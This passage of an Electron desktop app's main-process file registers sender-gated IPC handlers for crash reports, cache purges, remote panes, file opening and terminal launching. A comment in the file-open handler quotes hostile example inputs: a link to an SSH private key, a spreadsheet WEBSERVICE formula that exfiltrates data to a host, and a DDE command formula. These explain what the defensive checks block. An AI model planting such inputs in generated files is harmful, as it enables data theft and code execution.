    // front of the user. A manual SSH tunnel holding the primary port appears in
    // no remote-host config, so gate 2 passes for it by construction (see
    // `isGatewayLocalForWindow`, which can only consult configured hosts) — and
    // a remote renderer would then be able to pop a local Finder/Explorer
    // window and learn whether this machine has been crashing. Gate 3 is the
    // only one that positively identifies the listener.
    //
    // Every rejection is LOGGED, not silent. The UI renders a sender rejection
    // and a genuinely empty answer ("no crashes", "no WSL install") the same
    // way, so diagnostics are the only place those two causes can be told apart.
    //
    // Most callers throw the rejection through to the renderer as a hard
    // refusal. `app-menu:execute` is the exception (see its handler above): it
    // catches the throw, treats the outcome as a boolean, and uses it as a
    // PER-ACTION gate inside `executeMenuItem`. Both callers use the same
    // three gates — the difference is only what happens on rejection.
    //
    // (assertLocalDashboard is defined at createIpcRegistrar scope, above.)

    // Crash artifacts left by a previous run, so the dashboard can say "this
    // happened" instead of leaving the user to discover it themselves.

    deps.ipcMain.handle("crash-reports:get", async (event) => {
      await (0, deps.assertLocalDashboard)(event, "crash-reports:get");
      // Absent injection means the shell was assembled without a collector —
      // report "nothing to see" rather than failing the renderer's first call.
      return (0, deps.crashNoticeSummary)(
        typeof deps.crashScan === "function" ? (0, deps.crashScan)() : null,
        typeof deps.nativeLoggingStatus === "function" ? (0, deps.nativeLoggingStatus)() : null,
      );
    });

    // Reveal, never read. The renderer names no path and receives no path: this
    // resolves the log location in the trusted process from the scan it already
    // performed, so the channel cannot be turned into "open an arbitrary file
    // for me". Reveals the FILE (selected in its folder) rather than opening
    // it, because the useful gesture is "hand this directory over" — the log
    // sits beside chromium.log and the retained previous generation.
    deps.ipcMain.handle("crash-reports:reveal", async (event) => {
      await (0, deps.assertLocalDashboard)(event, "crash-reports:reveal");
      const scan = typeof deps.crashScan === "function" ? (0, deps.crashScan)() : null;
      if (!scan || !scan.crashLogPath) return { ok: false, error: "no crash log" };
      try {
        deps.shell.showItemInFolder(scan.crashLogPath);
        return { ok: true };
      } catch (e) {
        (0, deps.log)(`crash-reports:reveal failed: ${e && e.message}`);
        return { ok: false, error: String((e && e.message) || e) };
      }
    });

    // Purge the HTTP cache of ONE remote-crew pane origin. The renderer asks for
    // this when a pane's entry `<script type=module>` fires `error` (relayed as
    // `mc-embedded-boot stage=script-error`) and again on an explicit Retry:
    // a chunk 404 the gateway once served with `Cache-Control: immutable` is
    // replayed from this cache on every load, so no tunnel rebuild, re-mint or
    // gateway restart can ever get that pane past Loading -- only evicting the
    // entry can. Scope is the pane's ORIGIN and the `cache` data type only:
    // cookies, storage and the service worker are untouched, and the shell's
    // own origin is refused (see `purgeableOrigin`). Sender-gated like every
    // other channel that acts on this machine: the same preload serves a
    // connection window pointed at a REMOTE gateway, and only the local
    // dashboard shell -- the one that frames remote panes -- may evict a
    // loopback origin's cache; `purgeableOrigin` bounds WHICH origin, the gate
    // bounds WHO asks. After the gate, resolves to whether a purge ran and
    // never throws into the renderer: the reload that follows must go ahead
    // either way.
    deps.ipcMain.handle("pane:clear-http-cache", async (event, origin) => {
      await (0, deps.assertLocalDashboard)(event, "pane:clear-http-cache");
      const target = (0, deps.purgeableOrigin)(origin, deps.backendUrl);
      if (!target) {
        (0, deps.log)(`${deps.PANE_ASSETS_PREFIX} clear-http-cache refused origin=${String(origin).slice(0, 128)}`);
        return false;
      }
      const ses = event && event.sender && event.sender.session;
      if (!ses || typeof ses.clearData !== "function") {
        (0, deps.log)(`${deps.PANE_ASSETS_PREFIX} clear-http-cache unavailable origin=${target}`);
        return false;
      }
      try {
        await ses.clearData({ origins: [target], dataTypes: ["cache"] });
        (0, deps.log)(`${deps.PANE_ASSETS_PREFIX} clear-http-cache origin=${target} cleared`);
        return true;
      } catch (e) {
        (0, deps.log)(`${deps.PANE_ASSETS_PREFIX} clear-http-cache origin=${target} failed: ${e && e.message}`);
        return false;
      }
    });

    // What the remote Crews loaded in the asking window cost this machine, for
    // Settings -> Remote Crew. Read-only, and gated like the purge above: only
    // the local dashboard shell frames panes. `origins` are the SSH panes'
    // loopback origins as the renderer knows them; remote-crew-usage.js
    // filters them and walks the sender's own frames, so a renderer can only
    // learn about frames it already holds.
    deps.ipcMain.handle("remote-crew:usage", async (event, origins) => {
      await (0, deps.assertLocalDashboard)(event, "remote-crew:usage");
      const win = deps.windows.windowForWebContents(event.sender);
      const collected = (0, deps.collectPaneProcesses)({
        dashboard: event.sender,
        origins,
        backendUrl: deps.backendUrl,
        relayPids: (0, deps.relayPaneProcessIds)(win),
      });
      let metrics = [];
      try {
        metrics = deps.app.getAppMetrics();
      } catch {
        metrics = [];
      }
      return (0, deps.summarizeUsage)(collected, metrics);
    });

    // Forward the Remote Crew pane ports a window on the launch port shows.
    // In client-only mode that window's dashboard is a crew's gateway reached
    // through the app's managed forward, and each pane it frames loads a port
    // the crew's gateway opened on ITS machine, so the managed keeper must
    // carry those ports too (tunnel-keeper.js). Admitted only from a top frame
    // on the launch port's own dashboard origin, the one window the keeper's
    // forward serves; a pane, an embedded page or another port's window is
    // refused. The keeper itself answers null when this app keeps no forward
    // for the launch port, so a local gateway's dashboard asks once and loads.
    // A window's ports are released when it is destroyed.
    const paneForwardSenders = new Set();
    deps.ipcMain.handle("remote-crew:forward-pane-ports", async (event, ports) => {
      const channel = "remote-crew:forward-pane-ports";
      const sender = event && event.sender;
      if (!sender || !event.senderFrame || event.senderFrame !== sender.mainFrame) {
        (0, deps.log)(`${channel} rejected: sender is not a top frame`);
        throw new Error(`${channel} is restricted to the launch port's dashboard`);
      }
      let origin = "";
      try {
        origin = new URL(event.senderFrame.url).origin;
      } catch { /* an unreadable URL matches nothing */ }
      if (origin !== deps.backendUrl) {
        (0, deps.log)(`${channel} rejected for sender origin ${origin || "(unreadable)"}`);
        throw new Error(`${channel} is restricted to the launch port's dashboard`);
      }
      if (typeof deps.gateway.forwardPanePorts !== "function") return null;
      const owner = sender.id;
      if (!paneForwardSenders.has(owner) && typeof sender.once === "function") {
        paneForwardSenders.add(owner);
        sender.once("destroyed", () => {
          paneForwardSenders.delete(owner);
          deps.gateway.releasePaneForwards(owner);
        });
      }
      return deps.gateway.forwardPanePorts(owner, ports);
    });

    // WSL2 host-runtime readout, rendered read-only by the Host runtime card.
    // Sender-restricted ON PURPOSE: the discovery result is a fact about THIS
    // machine, so only WebContents served by this shell's own local gateway may
    // enumerate it. Connection windows pointed at a remote gateway share this
    // preload and must get a rejection instead of the host's distro inventory.
    deps.ipcMain.handle("wsl:detect", async (event) => {
      await (0, deps.assertLocalDashboard)(event, "wsl:detect");
      return (0, deps.detectWsl)();
    });

    // What the main window's close button does, whether the tray icon shows,
    // and whether minimizing hides the window to it. Deliberately narrower
    // than `assertLocalDashboard`, which would hide the rows from a main
    // window on a configured remote host and leave that user no way to change
    // them. The sender must be the main window's
    // top frame, still on its assigned dashboard origin. That trusts the main
    // window's dashboard, local or remote, with visible, reversible two-valued
    // preferences.
    const assertMainWindowDashboard = (event, channel) => {
      const refuse = (why) => {
        (0, deps.logGateRejection)(event.sender, `${channel} rejected: ${why}`);
        throw new Error(`${channel} is restricted to the main window's dashboard`);
      };
      const main = deps.windows.getMainWindow();
      if (!main || deps.windows.windowForWebContents(event.sender) !== main) {
        refuse("sender is not the main window");
      }
      if (!event.senderFrame || event.senderFrame !== event.sender.mainFrame) {
        refuse("sender is not the top frame");
      }
      let origin = "";
      let expected = "";
      try {
        origin = new URL(event.senderFrame.url).origin;
        expected = new URL(main._mcBackendUrl).origin;
      } catch {
        // An unreadable URL matches nothing.
      }
      if (!origin || origin !== expected) {
        refuse(`sender origin ${origin || "(unreadable)"} is not the main window's dashboard`);
      }
    };
    deps.ipcMain.handle("close-action:get", async (event) => {
      assertMainWindowDashboard(event, "close-action:get");
      return deps.windows.closeAction.get();
    });
    deps.ipcMain.handle("close-action:set", async (event, value) => {
      assertMainWindowDashboard(event, "close-action:set");
      return deps.windows.closeAction.set(value);
    });
    deps.ipcMain.handle("tray-icon:get", async (event) => {
      assertMainWindowDashboard(event, "tray-icon:get");
      return deps.windows.trayIcon.get();
    });
    deps.ipcMain.handle("tray-icon:set", async (event, show) => {
      assertMainWindowDashboard(event, "tray-icon:set");
      return deps.windows.trayIcon.set(show);
    });
    deps.ipcMain.handle("minimize-to-tray:get", async (event) => {
      assertMainWindowDashboard(event, "minimize-to-tray:get");
      return deps.windows.minimizeToTray.get();
    });
    deps.ipcMain.handle("minimize-to-tray:set", async (event, on) => {
      assertMainWindowDashboard(event, "minimize-to-tray:set");
      return deps.windows.minimizeToTray.set(on);
    });
    deps.ipcMain.handle("pet-content-protection:get", async (event) => {
      assertMainWindowDashboard(event, "pet-content-protection:get");
      return deps.petContentProtection.get();
    });
    deps.ipcMain.handle("pet-content-protection:set", async (event, on) => {
      assertMainWindowDashboard(event, "pet-content-protection:set");
      return deps.petContentProtection.set(on);
    });

    // Open a file the chat referenced in the user's own editor, by handing its
    // path to the OS default handler on the machine in front of them.
    //
    // Sibling to `crash-reports:reveal`, and gated the same way: this is not a
    // read, it is a LAUNCH on the local machine, so it takes the full
    // three-gate local-dashboard check. A connection window pointed at a REMOTE
    // gateway shares this preload, and must never be able to open a file on the
    // host running this shell.
    //
    // Trust nothing about the path either: the chat transcript is AGENT-authored
    // (and can carry externally-influenced content), so a hostile
    // `[open](/Users/me/.ssh/id_rsa)` must not become "launch this". Hence the
    // same validation shape the `mochi-pet:open-image` handler already uses:
    //   - realpathSync BEFORE the extension test, so a `.md` symlink to a key
    //     file is judged by what it actually resolves to;
    //   - a text/document extension allowlist — a fixed set, deliberately not
    //     user-extensible (a configurable list reopens the external-scheme
    //     surface external-scheme.js documents as rejected);
    //   - a regular-file requirement;
    //   - a non-empty `openPath` return means the OS refused; surface it rather
    //     than failing silently.
    // The chip that reaches this channel is only actionable after the gateway's
    // own /api/file-read probe has already confirmed a non-sensitive regular
    // file (is_sensitive_path), so the credential-path denylist is enforced
    // upstream; the checks here are defence in depth on the launch primitive.
    deps.ipcMain.handle("dashboard:open-file", async (event, filePath) => {
      await (0, deps.assertLocalDashboard)(event, "dashboard:open-file");
      if (typeof filePath !== "string" || filePath === "") {
        return { ok: false, error: "no path" };
      }
      const fs = require("fs");
      const nodePath = require("path");
      const { openPathHardened } = require("../../open-path");
      // ONLY extensions whose OS default handler opens the file in a
      // PLAIN-TEXT viewer/editor and CANNOT execute the file's contents. That
      // predicate -- not a hand-kept list -- is the security bar: shell.openPath
      // launches the OS default handler and the path is agent-authored, so any
      // type whose handler can run embedded content is arbitrary code execution.
      // Four families are therefore excluded, all reachable only through this
      // affordance (the built-in viewer, which renders inert, remains for them):
      //   - interpreter/shell scripts (`.js`/`.mjs`/`.cjs` -> Windows Script Host,
      //     `.py`/`.rb` -> interpreters, `.sh`/`.ps1` -> a shell);
      //   - browser ACTIVE DOCUMENTS (`.html`/`.htm`/`.svg`/`.xml`) -- the browser
      //     opens them at a `file://` origin and EXECUTES embedded JavaScript;
      //   - RICH DOCUMENTS whose default app has a content-execution surface
      //     (`.doc`/`.docx`/`.odt` -> Word/LibreOffice VBA/macros incl. AutoOpen,
      //     `.rtf` -> Word OLE, `.pdf` -> reader JavaScript). Legacy `.doc` is the
      //     clearest case (VBA/AutoOpen), but the whole family fails the predicate;
      //     and
      //   - SPREADSHEETS (`.csv`/`.tsv`/`.xls`/`.xlsx`/`.ods`). These LOOK like
      //     plain text, and that is the trap: the extension decides the app, and
      //     the default app for them is Excel / Numbers / LibreOffice Calc, which
      //     EVALUATES any cell opening with `=`, `+`, `-` or `@` as a formula. An
      //     agent-authored `=WEBSERVICE("http://host/"&A1)` exfiltrates the sheet
      //     and `=cmd|'/c ...'!A0` reaches DDE, so the bytes are executed by the
      //     handler even though nothing about the file is a program. Judge the
      //     predicate on the app that actually opens the type, not on how the
      //     bytes read to a human.
      const OPENABLE_EXTS = new Set([
        ".md", ".markdown", ".txt", ".text", ".rst", ".org", ".log",
        ".json", ".jsonc", ".json5", ".yaml", ".yml", ".toml", ".ini", ".cfg", ".conf", ".env",
        ".css", ".graphql", ".proto",
      ]);
      try {
        // realpath BEFORE the extension test: a `.md` symlink to a key file
        // must be judged by what it actually resolves to.
        const real = fs.realpathSync(filePath);
        if (!OPENABLE_EXTS.has(nodePath.extname(real).toLowerCase())) {
          return { ok: false, error: "unsupported file type" };
        }
        if (!fs.statSync(real).isFile()) {
          return { ok: false, error: "not a file" };
        }
        // Hand the launch to the hardened wrapper, not `shell.openPath`: on
        // Linux the bare `xdg-open` name resolves against the inherited PATH,
        // so an agent-writable leading entry would shadow the launcher and turn
        // an open into arbitrary code execution. `openPathHardened` narrows PATH
        // across the native launch and is a drop-in (same `Promise<string>`,
        // empty on success) -- it hardens WHICH launcher runs, while the
        // realpath/extension/isFile checks above decide WHAT it may open.
        // Non-empty return value means the OS refused to open it.
        const err = await openPathHardened(deps.shell, real);
        if (err) {
          (0, deps.log)(`dashboard:open-file: OS refused ${real}: ${err}`);
          return { ok: false, error: err };
        }
        return { ok: true };
      } catch (e) {
        (0, deps.log)(`dashboard:open-file refused: ${e && e.message}`);
        return { ok: false, error: String((e && e.message) || e) };
      }
    });

    // The OS-native folder chooser behind the "Open system folder picker" and
    // theme "Browse…" buttons (folder-pick.js). Gated like
    // `crash-reports:reveal`: a dialog is an action on the machine in front of
    // the user, and the folder it returns is a path on THIS machine, so it is
    // only meaningful to a window whose gateway runs here. A connection window
    // pointed at a remote gateway shares this preload and is refused.
    //
    // The renderer may suggest the folder the chooser starts in, and nothing
    // else; folder-pick.js checks it is an existing local directory and
    // otherwise starts in the home folder. The caller validates the chosen
    // path through the gateway before using it.
    deps.ipcMain.handle("dashboard:pick-folder", async (event, startFolder) => {
      await (0, deps.assertLocalDashboard)(event, "dashboard:pick-folder");
      return deps.pickFolder(event.sender, startFolder);
    });

    // Whether this window may use `dashboard:pick-folder`, so the picker shows
    // the button only where it works. Runs the same gate and answers a bare
    // boolean -- the same fact a gated channel's rejection already tells -- and
    // never opens a dialog.
    deps.ipcMain.handle("dashboard:can-pick-folder", async (event) => {
      try {
        await (0, deps.assertLocalDashboard)(event, "dashboard:can-pick-folder");
        return true;
      } catch {
        return false;
      }
    });

    // Connect with WakaTime finishes in the system browser: its callback needs
    // the state cookie of the browser that started the sign-in. The renderer
    // passes nothing; the only URL opened is this dashboard's WakaTime panel.
    // Answers whether the OS took the hand-off.
    deps.ipcMain.handle("wakatime:open-in-browser", async (event) => {
      await (0, deps.assertLocalDashboard)(event, "wakatime:open-in-browser");
      try {
        await deps.shell.openExternal(`${deps.backendUrl}/settings/usage?view=wakatime`);
        return true;
      } catch (e) {
        (0, deps.log)(`wakatime:open-in-browser failed: ${e && e.message}`);
        return false;
      }
    });

    // First-run setup's "connect to a crew on another machine" exit. It stops the
    // gateway this app started and reconnects the main window to a crew the
    // user names, so it is an action on the machine in front of the user and
    // takes the full three-gate check. The supervisor then decides from its own
    // state whether that window may switch: the main window only, on a gateway
    // this app spawned. The renderer supplies nothing either way.
    //
    // `can-...` answers a bare boolean so setup shows the link only where the
    // switch works, and never opens the form.
    deps.ipcMain.handle("first-run:can-use-remote-crew", async (event) => {
      try {
        await (0, deps.assertLocalDashboard)(event, "first-run:can-use-remote-crew");
      } catch {
        return false;
      }
      return deps.gateway.canSwitchToRemoteCrew(deps.windows.windowForWebContents(event.sender)) === true;
    });
    deps.ipcMain.handle("first-run:use-remote-crew", async (event) => {
      await (0, deps.assertLocalDashboard)(event, "first-run:use-remote-crew");
      return deps.gateway.switchToRemoteCrew(deps.windows.windowForWebContents(event.sender));
    });

    // Settings → About's Restart gateway. It stops and respawns the gateway this
    // app runs, so it takes the same three-gate check, and the supervisor alone
    // decides from its own state whether the sender's window may restart: the
    // main window, connected to a gateway this app spawned. `can-...` answers a
    // bare boolean so About shows the control only where the restart works.
    deps.ipcMain.handle("gateway:can-restart", async (event) => {
      try {
        await (0, deps.assertLocalDashboard)(event, "gateway:can-restart");
      } catch {
        return false;
      }
      return deps.gateway.canRestartGateway(deps.windows.windowForWebContents(event.sender)) === true;
    });
    deps.ipcMain.handle("gateway:restart", async (event) => {
      await (0, deps.assertLocalDashboard)(event, "gateway:restart");
      return deps.gateway.restartGateway(deps.windows.windowForWebContents(event.sender));
    });

    // Open the user's own terminal app in a project directory. Gated like
    // `dashboard:open-file` because it is a LAUNCH on the machine in front of
    // the user, and a connection window pointed at a remote gateway shares this
    // preload.
    //
    // `detect` lists the allowlisted apps installed here, for the Settings
    // picker; the pick itself is gateway config. `open` takes the opaque grant
    // the gateway minted after its own checks (owner, direct-local request,
    // integrated terminal enabled, an app picked) and starts nothing unless the
    // gateway redeems it. The app id and the directory come from that
    // redemption, the binary and argv from the allowlist in
    // external-terminal.js, and no OS opener is involved at any step.
    //
    // `detect` answers a refused window `{ apps: [], capable: false }` instead
    // of rejecting, as `dashboard:can-pick-folder` answers false: a desktop
    // window reaching a remote crew through an SSH tunnel is an ordinary
    // window that can never launch here, not a failed check, so the renderer
    // hides the row and the picker rather than reporting an error a Retry
    // cannot clear. The gate still runs (and logs) before any probe, so a
    // refused window learns only this one bit, and `open` keeps rejecting.
    deps.ipcMain.handle("external-terminal:detect", async (event) => {
      try {
        await (0, deps.assertLocalDashboard)(event, "external-terminal:detect");
      } catch {
        return { apps: [], capable: false };
      }
      // No allowlisted app for this platform (Windows): nothing to pick.
      if (!deps.externalTerminal.platformHasTerminals()) return { apps: [], capable: false };
      return { apps: deps.externalTerminal.detectTerminals(), capable: true };
    });
    deps.ipcMain.handle("external-terminal:open", async (event, grant) => {
      await (0, deps.assertLocalDashboard)(event, "external-terminal:open");
      return deps.externalTerminal.launchFromGrant(grant, {
        backendUrl: deps.backendUrl,
        getSecret: () => (0, deps.readInternalSecret)(deps.backendUrl),
        fetchFn: deps.gatewayFetchFn,
        log: deps.log,
      });
    });

    // Open a remote Crew reached through the Kiro relay, in its own window
    // (relay-crew-open.js). The renderer sends only the endpoint ID; main asks
    // this shell's own gateway for the access token with the local secret, so
    // neither the token nor the Crew URL crosses the bridge. Gated like
    // `external-terminal:open`, because a connection window pointed at a
    // remote gateway shares this preload. Never rejects: the dashboard gets
    // `{ ok }` or `{ ok: false, error }`.
    deps.ipcMain.handle("relay-crew:open", async (event, endpointId) => {
      if (!(0, deps.isEndpointId)(endpointId)) return { ok: false, error: "INVALID_ENDPOINT" };
      try {
        await (0, deps.assertLocalDashboard)(event, "relay-crew:open");
      } catch {
        return { ok: false, error: "UNAVAILABLE" };
      }
      return (0, deps.relayCrewOpener)().open(endpointId);
    });

    // Close every relay Crew window now: the dashboard calls this once its own
    // Sign out or Switch account has landed. Takes nothing from the renderer and
    // can only close. Gated like `relay-crew:open`. Reads the opener without
    // building it, so a shell that never opened a relay Crew does nothing.
    deps.ipcMain.handle("relay-crew:close-all", async (event) => {
      try {
        await (0, deps.assertLocalDashboard)(event, "relay-crew:close-all");
      } catch {
        return;
      }
      if (deps.relayOpener) deps.relayOpener.closeAll("SIGNED_OUT");
    });

    // A relay Crew as a pane in the main window, below the dashboard's own top
    // bar, instead of in a window of its own. Nothing in the dashboard calls
    // these yet. The renderer sends the endpoint ID and the pane's rect in CSS
    // px with its own viewport size (as `browser:set-bounds` does); main picks
    // the window and the dashboard view itself. The pane's page gets no preload,
    // so it can send none of these. Never rejects.
    const paneRect = (parent, rect, viewport) => {
      const content = parent.getContentBounds();
      return (0, deps.normalizeBounds)((0, deps.scaleRect)(rect, (0, deps.deriveScale)(viewport, content)), content);
    };
    // Other local dashboard windows hand their opens to the listening main dashboard.
    const relayHandoff = (0, deps.createRelayCrewHandoff)({ showMainWindow: (o) => deps.windows.showMainWindow(o) });
    deps.ipcMain.handle("relay-crew:open-requests", async (event, on, seq) => {
      try {
        await (0, deps.assertLocalDashboard)(event, "relay-crew:open-requests");
        assertMainWindowDashboard(event, "relay-crew:open-requests");
      } catch {
        return;
      }
      relayHandoff.listen(event.sender, on, seq);
    });
    // `ownHeader`: only a dashboard that says it keeps to its tab strip above
    // the pane has the Crew's page asked to draw its own header (#42922).
    deps.ipcMain.handle("relay-crew:open-pane", async (event, endpointId, rect, viewport, ownHeader) => {
      if (!(0, deps.isEndpointId)(endpointId)) return { ok: false, error: "INVALID_ENDPOINT" };
      const main = deps.windows.getMainWindow();
      try {
        await (0, deps.assertLocalDashboard)(event, "relay-crew:open-pane");
        if (main && deps.windows.windowForWebContents(event.sender) !== main) {
          if (!event.senderFrame || event.senderFrame !== event.sender.mainFrame) {
            (0, deps.logGateRejection)(event.sender, "relay-crew:open-pane rejected: sender is not the top frame");
            throw new Error("relay-crew:open-pane is restricted to a dashboard's top frame");
          }
          return relayHandoff.handOff(endpointId);
        }
        assertMainWindowDashboard(event, "relay-crew:open-pane");
      } catch {
        return { ok: false, error: "UNAVAILABLE" };
      }
      const parent = main;
      const bounds = paneRect(parent, rect, viewport);
      // Before any mint, like a bad ID.
      if (!bounds) return { ok: false, error: "INVALID_BOUNDS" };
      return (0, deps.relayCrewOpener)().open(endpointId, { parent, dashboard: parent._mcView, bounds, ownHeader: ownHeader === true });
    });

    // The warm set's background load: the main window's dashboard only, and never
    // handed off, so no other window can bring the main one forward with it.
    deps.ipcMain.handle("relay-crew:prewarm-pane", async (event, endpointId, rect, viewport, ownHeader) => {
      if (!(0, deps.isEndpointId)(endpointId)) return { ok: false, error: "INVALID_ENDPOINT" };
      try {
        await (0, deps.assertLocalDashboard)(event, "relay-crew:prewarm-pane");
        assertMainWindowDashboard(event, "relay-crew:prewarm-pane");
      } catch {
        return { ok: false, error: "UNAVAILABLE" };
      }
      const main = deps.windows.getMainWindow();
      const bounds = paneRect(main, rect, viewport);
      if (!bounds) return { ok: false, error: "INVALID_BOUNDS" };
      return (0, deps.relayCrewOpener)().prewarm(endpointId, { parent: main, dashboard: main._mcView, bounds, ownHeader: ownHeader === true });
    });

    // The calls that steer an open pane take it only from the dashboard view
    // that opened it. Synchronous, since bounds arrive on every resize. Answers
    // the pane's handle, or null and nothing changes.
    const paneForSender = (event, channel, endpointId) => {
      if (!(0, deps.isEndpointId)(endpointId) || !deps.relayOpener) return null;
      try {
        assertMainWindowDashboard(event, channel);
      } catch {
        return null;
      }
      const pane = deps.relayOpener.paneFor(endpointId);
      if (!pane) return null;
      if (pane.dashboard.webContents !== event.sender) {
        (0, deps.logGateRejection)(event.sender, `${channel} rejected: sender did not open this pane`);
        return null;
      }
      return pane.handle;
    };
    deps.ipcMain.handle("relay-crew:pane-bounds", (event, endpointId, rect, viewport) => {
      const pane = paneForSender(event, "relay-crew:pane-bounds", endpointId);
      if (pane) pane.setBounds(paneRect(deps.windows.getMainWindow(), rect, viewport));
    });
    // A local menu or dialog over the pane: the native view would paint above
    // it, so the pane hides while it is up (browser-view.js header note 2).
    deps.ipcMain.handle("relay-crew:pane-overlay", (event, endpointId, active) => {
      if (typeof active !== "boolean") return;
      const pane = paneForSender(event, "relay-crew:pane-overlay", endpointId);
      if (pane) pane.setOverlay(active);
    });
    // Another tab is in front of a warm pane: it stays loaded but hidden, and
    // shows only once both this and the overlay are off.
    deps.ipcMain.handle("relay-crew:pane-inactive", (event, endpointId, inactive) => {
      if (typeof inactive !== "boolean") return;
      const pane = paneForSender(event, "relay-crew:pane-inactive", endpointId);
      if (pane) pane.setInactive(inactive);
    });
    deps.ipcMain.handle("relay-crew:pane-close", (event, endpointId) => {
      const pane = paneForSender(event, "relay-crew:pane-close", endpointId);
      if (pane) pane.close();
    });
    // The bell's own reads and answers of an open pane's Crew. The method and path
    // are checked against a closed list (relay-crew-inbox.js); the token and the
    // Crew's address stay here, and what a read lists is redacted first. Never rejects.
    const { redactRead } = require("../../relay-crew-inbox");
    deps.ipcMain.handle("relay-crew:inbox", async (event, endpointId, method, path, body) => {
      try {
        await (0, deps.assertLocalDashboard)(event, "relay-crew:inbox");
      } catch {
        return { status: 403, body: { code: "relay_route_denied" } };
      }
      if (!paneForSender(event, "relay-crew:inbox", endpointId)) return { status: 503, body: { code: "proxy_peer_not_connected" } };
      const reply = await deps.relayOpener.inbox(endpointId, { method, path, body });
      return method === "GET" ? redactRead({ session: event.sender.session, backendUrl: deps.backendUrl }, reply) : reply;
    });
    deps.ipcMain.handle("relay-crew:pane-dnd", (event, endpointId, until, manual) => {
      const pane = paneForSender(event, "relay-crew:pane-dnd", endpointId);
      if (pane) pane.setHostDnd({ until: Number.isFinite(until) ? until : null, manual: manual === true });
    });

    // Connected computers (29949): the native consent for sharing this
    // computer with one of the local gateway's Remote Crews. The page passes
    // only that crew's id; the crew name, local tools and folder all come from
    // a consent-only desktop host this process spawns and the OS picker here,
    // and only that host writes the grant, so a page cannot widen what is
    // granted and no HTTP caller can grant at all. Registered only where the
    // preload exposes its bridge (Linux with a local gateway).
    if (deps.connectedComputersEnabled === true) {
      deps.ipcMain.handle("connected-computers:share", async (event, instanceId) => {
        await (0, deps.assertLocalDashboard)(event, "connected-computers:share");
        return deps.connectedComputers.shareFromDashboard(instanceId, {
          dialog: deps.dialog,
          window: deps.windows.windowForWebContents(event.sender) || null,
          openHost: deps.openConnectedComputersConsentHost,
        });
      });
    }
    deps.ipcMain.handle("zoom:get", (event) =>
      deps.windows.chrome.getZoom(event.sender));
    deps.ipcMain.handle("zoom:set", (event, factor) =>
      deps.windows.chrome.setZoom(event.sender, factor));
    deps.ipcMain.handle("zoom:step", (event, direction) =>
      deps.windows.chrome.stepZoom(event.sender, direction));

    // The window façade resolves every request from event.sender and keeps the
    // native panel internals private to that owning window.
    deps.ipcMain.handle("browser:open", (event, panelId, url) =>
      deps.windows.browser.open(event.sender, panelId, url));
    deps.ipcMain.handle("browser:navigate", (event, panelId, url) =>
      deps.windows.browser.navigate(event.sender, panelId, url));
    deps.ipcMain.handle("browser:set-bounds", (event, panelId, rect, viewport) =>
      deps.windows.browser.setBounds(event.sender, panelId, rect, viewport));
    deps.ipcMain.handle("browser:set-overlay", (event, panelId, active) =>
      deps.windows.browser.setOverlay(event.sender, panelId, active));
    deps.ipcMain.handle("browser:set-inactive", (event, panelId, value) =>
      deps.windows.browser.setInactive(event.sender, panelId, value));
    deps.ipcMain.handle("browser:close", (event, panelId) =>
      deps.windows.browser.close(event.sender, panelId));
    deps.ipcMain.handle("browser:get-state", (event, panelId) =>
      deps.windows.browser.getState(event.sender, panelId));
    // Element annotation on the native page (human-initiated; closed op set).
    deps.ipcMain.handle("browser:annotate", (event, panelId, op, args) =>
      deps.windows.browser.annotate(event.sender, panelId, op, args));

    deps.ipcMain.on("mic:denied", () => deps.windows.security.micDenied());

    // Diagnostics accept only the sender identity and payload. The window
    // owner enforces the primary-renderer attribution rule before buffering.
    deps.ipcMain.on("memory-sample", (event, payload) =>
      deps.windows.diagnostics.memorySample(event.sender, payload));

    deps.shellRegistered = true;
    return deps.summonDashboard;
  }

module.exports = { registerShell };
